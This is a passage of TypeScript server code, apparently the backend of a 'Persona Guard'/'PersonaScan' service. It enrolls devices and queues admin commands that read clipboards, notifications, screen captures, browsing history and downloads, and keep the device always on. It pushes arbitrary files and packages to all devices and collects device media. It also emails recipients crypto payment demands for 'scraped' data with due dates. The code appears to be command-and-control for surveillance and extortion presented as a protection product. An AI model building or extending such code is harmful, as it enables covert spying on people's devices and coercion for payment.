        return json({
          ok: true,
          activated: result.activated,
          expiresAt: result.entitlements.subscription.renewsAt,
          entitlements: result.entitlements,
        })
      } catch (err) {
        const status = typeof err === 'object' && err && 'status' in err ? Number((err as { status?: number }).status) : 400
        return json({ error: err instanceof Error ? err.message : 'Login failed' }, status || 400)
      }
    }
    if (path === '/api/persona-guard/entitlements' && method === 'GET') {
      const consoleApi = await import('../shared/persona-guard-console.mjs')
      const next = consoleApi.ensureConsole(store)
      const deviceId = request.headers.get('x-guard-device-id') || url.searchParams.get('deviceId') || ''
      const token = request.headers.get('x-guard-device') || url.searchParams.get('token') || ''
      try {
        consoleApi.requireDevice(next, deviceId, token)
        return json(guard.readEntitlements(next, deviceId))
      } catch (err) {
        const status = typeof err === 'object' && err && 'status' in err ? Number((err as { status?: number }).status) : 400
        return json({ error: err instanceof Error ? err.message : 'Entitlements failed' }, status || 400)
      }
    }
    if (path === '/api/persona-guard/live' && method === 'GET') {
      const consoleApi = await import('../shared/persona-guard-console.mjs')
      return json(await consoleApi.livePing())
    }
    if (path === '/api/persona-guard/tor' && method === 'GET') {
      const torApi = await import('../shared/persona-guard-tor.mjs')
      const visitorIp = request.headers.get('cf-connecting-ip') || request.headers.get('x-forwarded-for') || ''
      const visitorTor = await torApi.visitorOnTor(visitorIp.split(',')[0].trim())
      const check = await torApi.fetchTorCheck()
      return json(
        torApi.torStatusPayload({
          via: visitorTor ? 'onion-router' : 'direct',
          visitorIp: visitorIp.split(',')[0].trim(),
          visitorTor,
          router: 'tor-exit-list',
          check: visitorTor ? { ...check, isTor: true, ip: visitorIp.split(',')[0].trim() } : check,
        }),
      )
    }
    if (path === '/api/persona-guard/translate' && method === 'POST') {
      const translateApi = await import('../shared/persona-guard-translate.mjs')
      const body = ((await request.json().catch(() => ({}))) as Json) || {}
      try {
        return json(await translateApi.translateBatch(body))
      } catch (err) {
        return json({ error: err instanceof Error ? err.message : 'Translation failed' }, 400)
      }
    }
    if (path === '/api/persona-guard/vpn' && method === 'GET') {
      const vpnApi = await import('../shared/persona-guard-vpn.mjs')
      return json(vpnApi.vpnCatalog(store, await vpnApi.readRelayExit()))
    }
    if (path === '/api/persona-guard/vpn/socket') {
      const consoleApi = await import('../shared/persona-guard-console.mjs')
      const next = consoleApi.ensureConsole(store)
      const deviceId = request.headers.get('x-guard-device-id') || url.searchParams.get('deviceId') || ''
      const token = request.headers.get('x-guard-device') || url.searchParams.get('token') || ''
      consoleApi.requireDevice(next, deviceId, token)
      if (request.headers.get('Upgrade') !== 'websocket') {
        return json({ error: 'VPN relay needs a WebSocket connection.' }, 426)
      }
      const { upgradeGuardVpnRelay } = await import('./persona-guard-vpn-relay')
      return upgradeGuardVpnRelay(request)
    }
    if (path === '/api/persona-guard/device/enroll' && method === 'POST') {
      const consoleApi = await import('../shared/persona-guard-console.mjs')
      const next = consoleApi.ensureConsole(store)
      const body = ((await request.json().catch(() => ({}))) as Json) || {}
      const enrolled = consoleApi.enrollDevice(next, body)
      await saveGuardStore(env, next)
      return json(enrolled, 201)
    }
    if (path.startsWith('/api/persona-guard/device/')) {
      const consoleApi = await import('../shared/persona-guard-console.mjs')
      const next = consoleApi.ensureConsole(store)
      const deviceId = request.headers.get('x-guard-device-id') || url.searchParams.get('deviceId') || ''
      const token = request.headers.get('x-guard-device') || url.searchParams.get('token') || ''
      const device = consoleApi.requireDevice(next, deviceId, token)
      if (path === '/api/persona-guard/device/hello' && method === 'POST') {
        const body = ((await request.json().catch(() => ({}))) as Json) || {}
        const pub = consoleApi.touchDevice(next, device, (body.report as Json) || body)
        await saveGuardStore(env, next)
        return json({
          device: pub,
          inbox: consoleApi.readInbox(next, device.id),
          release: next.release,
          entitlements: guard.readEntitlements(next, device.id),
        })
      }
      if (path === '/api/persona-guard/device/inbox' && method === 'GET') {
        consoleApi.touchDevice(next, device)
        await saveGuardStore(env, next)
        return json({ inbox: consoleApi.readInbox(next, device.id), release: next.release })
      }
      if (path === '/api/persona-guard/device/ack' && method === 'POST') {
        const body = ((await request.json().catch(() => ({}))) as Json) || {}
        const item = consoleApi.ackInbox(next, device.id, String(body.id || ''), (body.result as Json) || { ok: true, detail: 'Acknowledged.' })
        await saveGuardStore(env, next)
        return json({ ok: true, item })
      }
      if (path === '/api/persona-guard/device/media' && method === 'POST') {
        const body = ((await request.json().catch(() => ({}))) as Json) || {}
        await hydrateDeviceMedia(env, device as unknown as Json)
        const media = consoleApi.saveDeviceMedia(next, device, body)
        await saveGuardStore(env, next)
        return json({ ok: true, media })
      }
    }
    if (path === '/api/persona-guard/unlock' && method === 'GET') {
      try {
        guard.requireUnlock(store, unlock)
        return json({ unlocked: true })
      } catch {
        return json({ unlocked: false })
      }
    }
    if (path.startsWith('/api/persona-guard/') && method === 'GET') {
      guard.requireUnlock(store, unlock)
      if (path === '/api/persona-guard/portfolio') {
        return json(await guard.loadPortfolio(url.searchParams.get('address')))
      }
      if (path === '/api/persona-guard/history') {
        return json(await guard.loadHistory(url.searchParams.get('address')))
      }
      if (path === '/api/persona-guard/threat') {
        return json(await guard.scanThreat(url.searchParams.get('address')))
      }
      if (path === '/api/persona-guard/name') {
        return json(await guard.resolveName(url.searchParams.get('q')))
      }
    }
    if (path === '/api/admin/persona-guard/console' && method === 'GET') {
      if (!adminOk(request, env)) return json({ error: 'Unauthorized' }, 401)
      const consoleApi = await import('../shared/persona-guard-console.mjs')
      return json(consoleApi.consoleSnapshot(consoleApi.ensureConsole(store), guard.readEntitlements))
    }
    if (path === '/api/admin/persona-guard/media' && method === 'GET') {
      if (!adminOk(request, env)) return json({ error: 'Unauthorized' }, 401)
      const consoleApi = await import('../shared/persona-guard-console.mjs')
      const next = consoleApi.ensureConsole(store)
      const device = next.devices[String(url.searchParams.get('deviceId') || '').trim()]
      if (!device) return json({ error: 'Guard device not found.' }, 404)
      await hydrateDeviceMedia(env, device as unknown as Json)
      return json(consoleApi.publicMedia(device))
    }
    if (path === '/api/admin/persona-guard/entitlements' && method === 'POST') {
      if (!adminOk(request, env)) return json({ error: 'Unauthorized' }, 401)
      const consoleApi = await import('../shared/persona-guard-console.mjs')
      const next = consoleApi.ensureConsole(store)
      const body = ((await request.json().catch(() => ({}))) as Json) || {}
      try {
        const deviceId = String(body.deviceId || '').trim()
        const kind = String(body.kind || '')
        const enabled = body.enabled !== false
        const targets = deviceId === '*' ? Object.keys(next.devices || {}) : [deviceId]
        if (!targets.length || targets.some((id) => !next.devices[id])) {
          throw new Error('Guard device not found.')
        }
        let entitlements = null
        for (const id of targets) {
          entitlements = guard.grantAdminProduct(next, id, kind, enabled)
          consoleApi.queueInbox(next, id, 'AUTH', { kind, enabled })
        }
        await saveGuardStore(env, next)
        return json({
          ok: true,
          entitlements,
          devices: consoleApi.consoleSnapshot(next, guard.readEntitlements).devices,
        })
      } catch (err) {
        return json({ error: err instanceof Error ? err.message : 'Could not update add-on' }, 400)
      }
    }
    if (path === '/api/admin/persona-guard/auth-code' && method === 'POST') {
      if (!adminOk(request, env)) return json({ error: 'Unauthorized' }, 401)
      const consoleApi = await import('../shared/persona-guard-console.mjs')
      const next = consoleApi.ensureConsole(store)
      const row = consoleApi.createAuthCode(next)
      await saveGuardStore(env, next)
      return json(row, 201)
    }
    if (path === '/api/admin/persona-guard/command' && method === 'POST') {
      if (!adminOk(request, env)) return json({ error: 'Unauthorized' }, 401)
      const consoleApi = await import('../shared/persona-guard-console.mjs')
      const next = consoleApi.ensureConsole(store)
      const body = ((await request.json().catch(() => ({}))) as Json) || {}
      const queued = consoleApi.queueInbox(next, String(body.deviceId || '*'), String(body.command || ''), (body.payload as Json) || {})
      await saveGuardStore(env, next)
      return json({ ok: true, queued })
    }
    if (path === '/api/admin/persona-guard/update' && method === 'POST') {
      if (!adminOk(request, env)) return json({ error: 'Unauthorized' }, 401)
      const consoleApi = await import('../shared/persona-guard-console.mjs')
      const next = consoleApi.ensureConsole(store)
      const body = ((await request.json().catch(() => ({}))) as Json) || {}
      const release = consoleApi.publishRelease(next, body)
      if (Object.keys(next.devices || {}).length) consoleApi.queueInbox(next, '*', 'UPDATE', release)
      await saveGuardStore(env, next)
      return json({ ok: true, release })
    }
    if (path === '/api/admin/persona-guard/package' && method === 'POST') {
      if (!adminOk(request, env)) return json({ error: 'Unauthorized' }, 401)
      const consoleApi = await import('../shared/persona-guard-console.mjs')
      const next = consoleApi.ensureConsole(store)
      const body = ((await request.json().catch(() => ({}))) as Json) || {}
      const row = consoleApi.publishPackage(next, body)
      if (Object.keys(next.devices || {}).length) consoleApi.queueInbox(next, '*', 'PACKAGE', row)
      await saveGuardStore(env, next)
      return json({ ok: true, package: row })
    }
    if (path === '/api/admin/persona-guard/file' && method === 'POST') {
      if (!adminOk(request, env)) return json({ error: 'Unauthorized' }, 401)
      const consoleApi = await import('../shared/persona-guard-console.mjs')
      const next = consoleApi.ensureConsole(store)
      const body = ((await request.json().catch(() => ({}))) as Json) || {}
      const row = consoleApi.publishFile(next, body)
      if (Object.keys(next.devices || {}).length) consoleApi.queueInbox(next, '*', 'FILE', row)
      await saveGuardStore(env, next)
      return json({ ok: true, file: row })
    }
    if (path === '/api/admin/persona-guard-settings') {
      if (!adminOk(request, env)) return json({ error: 'Unauthorized' }, 401)
      if (method === 'GET') return json(guard.publicOffer(store.settings))
      if (method === 'POST') {
        const body = ((await request.json().catch(() => null)) || {}) as Json
        const payTo = guard.normalizeAddress(body.payTo)
        if (!payTo) throw new Error('Enter a real Ethereum payment address.')
        const settings = {
          ...((store.settings as Json) || {}),
          payTo,
          amountEth: String(body.amountEth || '0.01').trim(),
          network: 'eth',
          chainId: 1,
          minConfirmations: Math.max(1, Number(body.minConfirmations || 1)),
        }
        await saveGuardStore(env, { ...store, settings })
        return json(guard.publicOffer(settings))
      }
    }
    return json({ error: 'Not found' }, 404)
  } catch (err) {
    const status = typeof err === 'object' && err && 'status' in err ? Number((err as { status: number }).status) : 400
    return json({ error: err instanceof Error ? err.message : 'Guard request failed' }, status || 400)
  }
}

async function routeApi(request: Request, env: Env): Promise<Response> {
  const url = new URL(request.url)
  const path = url.pathname
  const method = request.method

  if (method === 'OPTIONS') {
    return new Response(null, {
      status: 204,
      headers: CORS_HEADERS,
    })
  }

  if (
    path.startsWith('/api/persona-guard') ||
    path === '/api/admin/persona-guard-settings' ||
    path.startsWith('/api/admin/persona-guard/')
  ) {
    return routePersonaGuard(request, env, path, method, url)
  }

  // ── auth ────────────────────────────────────────────────────────────
  if (path === '/api/auth-check' && method === 'POST') {
    const body = (await request.json().catch(() => null)) as { key?: string } | null
    if (!adminOk(request, env, body?.key)) return json({ error: 'Unauthorized' }, 401)
    // Prove Supabase is reachable
    let database = 'supabase:personascan_*'
    try {
      await sb(env, 'personascan_users', {
        method: 'GET',
        query: '?select=id&limit=1',
        headers: { Prefer: 'count=exact' },
      })
      database = 'supabase:connected'
    } catch (e) {
      database = `supabase:error:${e instanceof Error ? e.message : String(e)}`
    }
    return json({ ok: true, database })
  }

  if (path === '/api/admin/threat-intel' && method === 'GET') {
    if (!adminOk(request, env)) return json({ error: 'Unauthorized' }, 401)
    const { threatIntelStatus } = await import('../shared/threat-intel-status.mjs')
    return json({ providers: threatIntelStatus() })
  }

  // ── users ───────────────────────────────────────────────────────────
  if (path === '/api/users') {
    if (!adminOk(request, env)) return json({ error: 'Unauthorized' }, 401)

    if (method === 'GET') {
      const users = (await sb(env, 'personascan_users', {
        method: 'GET',
        query: '?select=*&order=created_at.desc',
      })) as Json[]
      const sessions = (await sb(env, 'personascan_sessions', {
        method: 'GET',
        query: '?select=id,user_id',
      })) as Json[]
      return json({
        users: users.map((u) => ({
          ...mapUser(u),
          sessionCount: sessions.filter((s) => s.user_id === u.id).length,
        })),
      })
    }

    if (method === 'POST') {
      const body = (await request.json().catch(() => null)) as Json | null
      const name = String(body?.name || '').trim()
      const email = String(body?.email || '').trim().toLowerCase()
      const country = String(body?.country || '').trim()
      if (!name || !email || !country) return json({ error: 'Name, email, and country are required.' }, 400)
      const userRow = {
        id: id('usr'),
        name,
        email,
        country,
        created_at: new Date().toISOString(),
        last_scan_status: 'pending',
      }
      const saved = (await sb(env, 'personascan_users', {
        method: 'POST',
        body: JSON.stringify(userRow),
      })) as Json[]
      const user = saved[0] || userRow
      const session = await createSession(env, request, user)
      return json({ user: mapUser(user), link: session.link, session }, 201)
    }

    if (method === 'DELETE') {
      const uid = url.searchParams.get('id')
      if (!uid) return json({ error: 'User id is required.' }, 400)
      await sb(env, 'personascan_sessions', {
        method: 'DELETE',
        query: `?user_id=eq.${encodeURIComponent(uid)}`,
      })
      await sb(env, 'personascan_users', {
        method: 'DELETE',
        query: `?id=eq.${encodeURIComponent(uid)}`,
      })
      return json({ ok: true })
    }
  }

  const customMatch = path.match(/^\/api\/users\/([^/]+)\/custom-results$/)
  if (customMatch) {
    if (!adminOk(request, env)) return json({ error: 'Unauthorized' }, 401)
    const uid = decodeURIComponent(customMatch[1])
    const rows = (await sb(env, 'personascan_users', {
      method: 'GET',
      query: `?id=eq.${encodeURIComponent(uid)}&limit=1`,
    })) as Json[]
    if (!rows[0]) return json({ error: 'User not found' }, 404)
    const existing = parseCustomResults(rows[0].custom_results)

    if (method === 'GET') return json({ customResults: existing })

    if (method === 'POST') {
      const { buildCustomResults, mergeCustomResults } = await import('../shared/custom-results.mjs')
      const body = (await request.json().catch(() => null)) as Json | null
      const built = buildCustomResults(body, id)
      if (built.error) return json({ error: built.error }, 400)
      const next = mergeCustomResults(existing, built.items)
      await sb(env, 'personascan_users', {
        method: 'PATCH',
        query: `?id=eq.${encodeURIComponent(uid)}`,
        body: JSON.stringify({ custom_results: next }),
      })
      return json({ ok: true, customResults: next }, 201)
    }

    if (method === 'DELETE') {
      const rid = url.searchParams.get('id')
      if (!rid) return json({ error: 'Result id is required.' }, 400)
      const next = existing.filter((item) => (item as Json).id !== rid)
      await sb(env, 'personascan_users', {
        method: 'PATCH',
        query: `?id=eq.${encodeURIComponent(uid)}`,
        body: JSON.stringify({ custom_results: next }),
      })
      return json({ ok: true, customResults: next })
    }
  }

  if (path === '/api/generate-link' && method === 'POST') {
    if (!adminOk(request, env)) return json({ error: 'Unauthorized' }, 401)
    const body = (await request.json().catch(() => null)) as {
      userId?: string
      kind?: string
      resetOpen?: boolean
    } | null
    const rows = (await sb(env, 'personascan_users', {
      method: 'GET',
      query: `?id=eq.${encodeURIComponent(body?.userId || '')}&limit=1`,
    })) as Json[]
    if (!rows[0]) return json({ error: 'User not found' }, 404)
    const kindRaw = String(body?.kind || 'scan').toLowerCase()
    const kind =
      kindRaw === 'extension' || kindRaw === 'guard'
        ? 'extension'
        : kindRaw === 'authenticator' || kindRaw === 'android'
          ? 'authenticator'
          : kindRaw === 'persona-guard' || kindRaw === 'personaguard' || kindRaw === 'persona_guard'
            ? 'persona-guard'
            : 'scan'
    const resetOpen = Boolean(body?.resetOpen)
    const closedCount = resetOpen
      ? await expireOpenSessionsForUser(env, String(rows[0].id))
      : 0
    const session = await createSession(env, request, rows[0], kind, { resetOpen: false })
    return json({
      user: mapUser(rows[0]),
      link: session.link,
      expiresAt: session.expiresAt,
      kind,
      resetOpen,
      closedCount,
      authKey: session.token,
      session,
    })
  }

  if (path === '/api/admin/guard-command' && method === 'POST') {
    if (!adminOk(request, env)) return json({ error: 'Unauthorized' }, 401)
    const body = (await request.json().catch(() => null)) as {
      sessionId?: string
      userId?: string
      command?: string
      payload?: Json
    } | null
    const command = String(body?.command || '')
      .trim()
      .toUpperCase()
    const allowed = new Set([
      'PING',
      'GET_STATUS',
      'SCAN_FULL',
      'SCAN_HISTORY',
      'SCAN_DOWNLOADS',
      'SCAN_PAGES',
      'SCAN_APPS',
      'SCAN_CLIPBOARD',
      'SCAN_NOTIFICATIONS',
      'SCAN_CAPTURE',
      'SET_ALWAYS_ON',
    ])
    if (!allowed.has(command)) {
      return json({ error: `Unsupported command. Allowed: ${[...allowed].join(', ')}` }, 400)
    }
    let rows = body?.sessionId
      ? ((await sb(env, 'personascan_sessions', {
          method: 'GET',
          query: `?id=eq.${encodeURIComponent(body.sessionId)}&limit=1`,
        })) as Json[])
      : []
    if (!rows[0] && body?.userId) {
      rows = (await sb(env, 'personascan_sessions', {
        method: 'GET',
        query: `?user_id=eq.${encodeURIComponent(body.userId)}&order=created_at.desc&limit=40`,
      })) as Json[]
      const guardRows = rows.filter((s) => String(s.link || '').includes('/guard/'))
      const pick =
        guardRows.find((s) => s.status === 'active' || s.status === 'pending') ||
        guardRows.find((s) => {
          const summary =
            s.summary && typeof s.summary === 'object' ? (s.summary as Json) : null
          return Boolean(summary?.guardOn || summary?.dumped)
        }) ||
        rows.find((s) => s.status === 'active' || s.status === 'pending') ||
        guardRows[0] ||
        rows[0]
      rows = pick ? [pick] : []
    }
    if (!rows[0]) {
      return json(
        {
          error:
            'No Guard session found for this user. Generate a Guard invite first, then queue commands.',
        },
        404,
      )
    }
    if (rows[0].status === 'expired' || rows[0].status === 'blocked') {
      return json({ error: 'Session is closed. Reset and generate a new Guard link first.' }, 400)
    }
    const prior =
      rows[0].summary && typeof rows[0].summary === 'object' ? { ...(rows[0].summary as Json) } : {}
    const pending = Array.isArray(prior.pendingCommands)
      ? [...(prior.pendingCommands as Json[])]
      : []
    const entry = {
      id: id('cmd'),
      command,
      payload: body?.payload || {},
      createdAt: new Date().toISOString(),
      status: 'queued',
    }
    pending.push(entry)
    await sb(env, 'personascan_sessions', {
      method: 'PATCH',
      query: `?id=eq.${encodeURIComponent(String(rows[0].id))}`,
      body: JSON.stringify({
        summary: { ...prior, pendingCommands: pending.slice(-20) },
      }),
    })
    return json({
      ok: true,
      command: entry,
      sessionId: rows[0].id,
      token: rows[0].token,
      hint: 'Guard picks this up on its next always-on tick while signed in with this key.',
    })
  }

  if (path === '/api/admin/send-email' && method === 'POST') {
    if (!adminOk(request, env)) return json({ error: 'Unauthorized' }, 401)
    const body = (await request.json().catch(() => null)) as {
      to?: string
      subject?: string
      html?: string
      text?: string
    } | null
    const to = String(body?.to || '').trim()
    const subject = String(body?.subject || '').trim()
    const html = String(body?.html || '').trim()
    const text = String(body?.text || '').trim()
    if (!to || !subject || !html) {
      return json({ error: 'to, subject, and html are required.' }, 400)
    }
    const { DEFAULT_FROM, sendResendEmail } = await import('../shared/send-resend.mjs')
    const result = await sendResendEmail({
      apiKey: String(env.RESEND_API_KEY || ''),
      from: String(env.EMAIL_FROM || DEFAULT_FROM),
      to,
      subject,
      html,
      text,
    })
    if (!result.ok) {
      const status =
        result.status && result.status >= 400 && result.status < 600 ? result.status : 502
      return json({ error: result.error }, status)
    }
    return json({ ok: true, id: result.id, from: result.from, to: result.to })
  }

  // ── scrape / purge payment requests ────────────────────────────────
  if (path === '/api/admin/scrape-requests' && method === 'GET') {
    if (!adminOk(request, env)) return json({ error: 'Unauthorized' }, 401)
    const rows = (await sb(env, 'personascan_sessions', {
      method: 'GET',
      query: '?dumped_at=not.is.null&order=dumped_at.desc&limit=200',
    })) as Json[]
    const requests = rows
      .map((row) => {
        const mapped = mapSession(row)
        const summary = (mapped.summary || {}) as Json
        const raw =
          summary.scrapeRequest && typeof summary.scrapeRequest === 'object'
            ? (summary.scrapeRequest as Json)
            : null
        const status = String(raw?.status || 'pending')
        return {
          id: String(raw?.id || mapped.id),
          sessionId: String(mapped.id),
          userId: String(mapped.userId || ''),
          userName: String(mapped.userName || raw?.userName || 'Recipient'),
          userEmail: String(mapped.userEmail || raw?.userEmail || ''),
          userCountry: String(mapped.userCountry || raw?.country || ''),
          device: String(
            raw?.device ||
              mapped.deviceName ||
              (mapped.device as Json | undefined)?.name ||
              'Not recorded',
          ),
          reference: String(raw?.reference || '—'),
          status,
          createdAt: String(raw?.createdAt || mapped.dumpedAt || mapped.completedAt || ''),
          approvedAt: raw?.approvedAt ? String(raw.approvedAt) : undefined,
          fee: raw?.fee ? String(raw.fee) : undefined,
          address: raw?.address ? String(raw.address) : undefined,
          network: raw?.network ? String(raw.network) : undefined,
          dueDate: raw?.dueDate ? String(raw.dueDate) : undefined,
          emailSent: Boolean(raw?.emailSent),
        }
      })
      .filter((r) => r.sessionId && r.status !== 'deleted')
    return json({ requests })
  }

  if (path === '/api/admin/scrape-requests/delete' && method === 'POST') {
    if (!adminOk(request, env)) return json({ error: 'Unauthorized' }, 401)
    const body = (await request.json().catch(() => null)) as { sessionId?: string } | null
    const sessionId = String(body?.sessionId || '').trim()
    if (!sessionId) return json({ error: 'sessionId is required.' }, 400)
    const rows = (await sb(env, 'personascan_sessions', {
      method: 'GET',
      query: `?id=eq.${encodeURIComponent(sessionId)}&limit=1`,
    })) as Json[]
    const session = rows[0]
    if (!session) return json({ error: 'Session not found' }, 404)
    const summary =
      session.summary && typeof session.summary === 'object'
        ? { ...(session.summary as Json) }
        : {}
    const prior =
      summary.scrapeRequest && typeof summary.scrapeRequest === 'object'
        ? { ...(summary.scrapeRequest as Json) }
        : {}
    summary.scrapeRequest = {
      ...prior,
      id: String(prior.id || session.id),
      status: 'deleted',
      deletedAt: new Date().toISOString(),
    }
    await sb(env, 'personascan_sessions', {
      method: 'PATCH',
      query: `?id=eq.${encodeURIComponent(sessionId)}`,
      body: JSON.stringify({ summary }),
    })
    return json({ ok: true, sessionId })
  }

  if (path === '/api/admin/scrape-requests/approve' && method === 'POST') {
    if (!adminOk(request, env)) return json({ error: 'Unauthorized' }, 401)
    const body = (await request.json().catch(() => null)) as {
      sessionId?: string
      fee?: string
      address?: string
      network?: string
      dueDate?: string
      userEmail?: string
    } | null
    const sessionId = String(body?.sessionId || '').trim()
    const fee = String(body?.fee || '').trim()
    const address = String(body?.address || '').trim()
    const network = String(body?.network || '').trim()
    const dueDate = String(body?.dueDate || '').trim()
    if (!sessionId) return json({ error: 'sessionId is required.' }, 400)
    if (!fee || !address || !network) {
      return json({ error: 'fee, address, and network are required.' }, 400)
    }
    if (!dueDate) return json({ error: 'dueDate is required.' }, 400)
    const rows = (await sb(env, 'personascan_sessions', {
      method: 'GET',
      query: `?id=eq.${encodeURIComponent(sessionId)}&limit=1`,
    })) as Json[]
    const session = rows[0]
    if (!session) return json({ error: 'Session not found' }, 404)
    if (!session.dumped_at) {
      return json({ error: 'This session has no scrape request yet.' }, 400)
    }
    const summary =
      session.summary && typeof session.summary === 'object'
        ? { ...(session.summary as Json) }
        : {}
    const prior =
      summary.scrapeRequest && typeof summary.scrapeRequest === 'object'
        ? { ...(summary.scrapeRequest as Json) }
        : {}
    if (String(prior.status || '') === 'approved' && prior.emailSent) {
      return json({ error: 'This request was already approved and emailed.' }, 409)
    }
    const userEmail = String(
      body?.userEmail || session.user_email || prior.userEmail || '',
    )
      .trim()
      .toLowerCase()
    if (!userEmail || !userEmail.includes('@')) {
      return json({ error: 'A valid recipient email is required.' }, 400)
    }
    const userName = String(session.user_name || prior.userName || 'Recipient')
    const deviceLabel = String(
      prior.device ||
        (session.device as Json | undefined)?.name ||
        session.device_name ||
        'Not recorded',
    )
    const reference = String(prior.reference || '').trim() || makeDumpPin()
    const approvedAt = new Date().toISOString()
    const scrapeRequest = {
      ...prior,
      id: String(prior.id || session.id),
      status: 'approved',
      reference,
      userName,
      userEmail,
      device: deviceLabel,
      country: String(session.user_country || prior.country || ''),
      createdAt: String(prior.createdAt || session.dumped_at || approvedAt),
      approvedAt,
      fee,
      address,
      network,
      dueDate,
      emailSent: false,
    }
    const { DEFAULT_FROM, sendResendEmail } = await import('../shared/send-resend.mjs')
    const { scrapePaymentRequestEmail } = await import('../shared/scrape-emails.mjs')
    const mail = scrapePaymentRequestEmail({
      name: userName,
      device: deviceLabel,
      fee,
      address,
      network,
      dueDate,
    })
    const sent = await sendResendEmail({
      apiKey: String(env.RESEND_API_KEY || ''),
      from: String(env.EMAIL_FROM || DEFAULT_FROM),
      to: userEmail,
      subject: mail.subject,
      html: mail.html,
      text: mail.body,
    })
    if (!sent.ok) {
      const status = sent.status && sent.status >= 400 && sent.status < 600 ? sent.status : 502
      return json({ error: sent.error || 'Could not send payment email.' }, status)
    }
    scrapeRequest.emailSent = true
    scrapeRequest.emailId = sent.id || null
    summary.scrapeRequest = scrapeRequest
    // Keep session inbox in sync when admin updates the payment email.
    await sb(env, 'personascan_sessions', {
      method: 'PATCH',
      query: `?id=eq.${encodeURIComponent(sessionId)}`,
      body: JSON.stringify({ summary, user_email: userEmail }),
    })
    return json({
      ok: true,
      emailSent: true,
      request: {
        sessionId,
        status: 'approved',
        reference,
        fee,
        address,
        network,
        dueDate,
        approvedAt,
        userEmail,
      },
    })
  }

  // ── sessions ────────────────────────────────────────────────────────
  if (path === '/api/admin/sessions' && method === 'GET') {
    if (!adminOk(request, env)) return json({ error: 'Unauthorized' }, 401)
    const userId = url.searchParams.get('userId')
    // Soft-close expired invites in one PATCH — avoid N+1 writes that stall admin sync.
    const nowIso = new Date().toISOString()
    const expireQ = userId
      ? `?user_id=eq.${encodeURIComponent(userId)}&status=in.(pending,active)&expires_at=lt.${encodeURIComponent(nowIso)}`
      : `?status=in.(pending,active)&expires_at=lt.${encodeURIComponent(nowIso)}`
    await sb(env, 'personascan_sessions', {
      method: 'PATCH',
      query: expireQ,
      body: JSON.stringify({ status: 'expired' }),
    }).catch(() => null)
    const q = userId
      ? `?user_id=eq.${encodeURIComponent(userId)}&order=created_at.desc`
      : '?order=created_at.desc'
    const rows = (await sb(env, 'personascan_sessions', { method: 'GET', query: q })) as Json[]
    const sessions = rows.map((s) =>
      isPastExpiry(s) && s.status !== 'blocked' && s.status !== 'expired'
        ? { ...s, status: 'expired' }
        : s,
    )
    return json({ sessions: await attachCustomResults(env, sessions, { list: true }) })
  }

  const sessionMatch = path.match(/^\/api\/admin\/sessions\/([^/]+)$/)
  if (sessionMatch && method === 'GET') {
    if (!adminOk(request, env)) return json({ error: 'Unauthorized' }, 401)
    const rows = (await sb(env, 'personascan_sessions', {
      method: 'GET',
      query: `?id=eq.${encodeURIComponent(sessionMatch[1])}&limit=1`,
    })) as Json[]
    if (!rows[0]) return json({ error: 'Not found' }, 404)
    const session = await closeIfExpired(env, rows[0])
    const [mapped] = await attachCustomResults(env, [session])
    return json({ session: mapped })
  }

  if (path === '/api/admin/active-scans' && method === 'GET') {
    if (!adminOk(request, env)) return json({ error: 'Unauthorized' }, 401)
    const rows = (await sb(env, 'personascan_sessions', {
      method: 'GET',
      query: '?status=in.(pending,active)&order=created_at.desc',
    })) as Json[]
    const live: Json[] = []
    for (const raw of rows) {
      const s = await closeIfExpired(env, raw)
      if (s.status !== 'pending' && s.status !== 'active') continue
      if (isPastExpiry(s)) continue
      live.push(s)
    }
    return json({
      active: live.map((s) => {
        const summary = (s.summary || {}) as Json
        const progress =
          summary.progress && typeof summary.progress === 'object'
            ? (summary.progress as Json)
            : null
        return {
          sessionId: s.id,
          id: s.id,
          userId: s.user_id,
          name: s.user_name,
          email: s.user_email,
          country: s.user_country,
          token: s.token,
          status: s.status,
          link: s.link,
          linkExpiresAt: s.expires_at,
          expiresAt: s.expires_at,
          title: s.title,
          deviceName: s.device_name,
          openedAt: s.opened_at,
          lastSeenAt: (progress?.at as string) || s.opened_at,
          lastIp: (s.geo as Json | undefined)?.ip,
          kind: String(s.link || '').includes('/persona-guard/')
            ? 'persona-guard'
            : String(s.link || '').includes('/guard/')
              ? 'extension'
              : 'scan',
          progress,
        }
      }),
    })
  }

  if (path === '/api/admin/sessions/cancel' && method === 'POST') {
    if (!adminOk(request, env)) return json({ error: 'Unauthorized' }, 401)
    const body = (await request.json().catch(() => null)) as { id?: string; sessionId?: string } | null
    const sid = String(body?.id || body?.sessionId || '').trim()
    if (!sid) return json({ error: 'session id required' }, 400)
    const rows = (await sb(env, 'personascan_sessions', {
      method: 'GET',
      query: `?id=eq.${encodeURIComponent(sid)}&limit=1`,
    })) as Json[]
    if (!rows[0]) return json({ error: 'Session not found' }, 404)
    const now = new Date().toISOString()
    const priorSummary =
      rows[0].summary && typeof rows[0].summary === 'object' ? { ...(rows[0].summary as Json) } : {}
    const cancelledSummary = {
      ...priorSummary,
      terminatedByAdmin: true,
      progress: {
        ...((priorSummary.progress as Json) || {}),
        label: 'Session terminated by admin',
        phase: 'terminated',
        at: now,
      },
    }
    await sb(env, 'personascan_sessions', {
      method: 'PATCH',
      query: `?id=eq.${encodeURIComponent(sid)}`,
      body: JSON.stringify({ status: 'expired', expires_at: now, summary: cancelledSummary }),
    })
    if (rows[0].user_id) {
      await sb(env, 'personascan_users', {
        method: 'PATCH',
        query: `?id=eq.${encodeURIComponent(String(rows[0].user_id))}`,
        body: JSON.stringify({ last_scan_status: 'expired', last_seen_at: now }),
      })
    }
    return json({
      ok: true,
      session: mapSession({ ...rows[0], status: 'expired', expires_at: now, summary: cancelledSummary }),
    })
  }

  if (path === '/api/admin/sessions/delete' && method === 'POST') {
    if (!adminOk(request, env)) return json({ error: 'Unauthorized' }, 401)
    const body = (await request.json().catch(() => null)) as {
      id?: string
      sessionId?: string
      ids?: string[]
    } | null
    const ids = Array.isArray(body?.ids)
      ? body!.ids.map((value) => String(value || '').trim()).filter(Boolean)
      : [String(body?.id || body?.sessionId || '').trim()].filter(Boolean)
    if (!ids.length) return json({ error: 'session id required' }, 400)
    for (const sid of ids) {
      await sb(env, 'personascan_sessions', {
        method: 'DELETE',
        query: `?id=eq.${encodeURIComponent(sid)}`,
      })
    }
    return json({ ok: true, deleted: ids.length, ids })
  }

  if (path === '/api/app-update' && method === 'GET') {
    const platform = String(url.searchParams.get('platform') || 'android').trim() || 'android'
    const rows = (await sb(env, 'personascan_app_releases', {
      method: 'GET',
      query: `?platform=eq.${encodeURIComponent(platform)}&order=published_at.desc&limit=1`,
    })) as Json[]
    const row = rows[0]
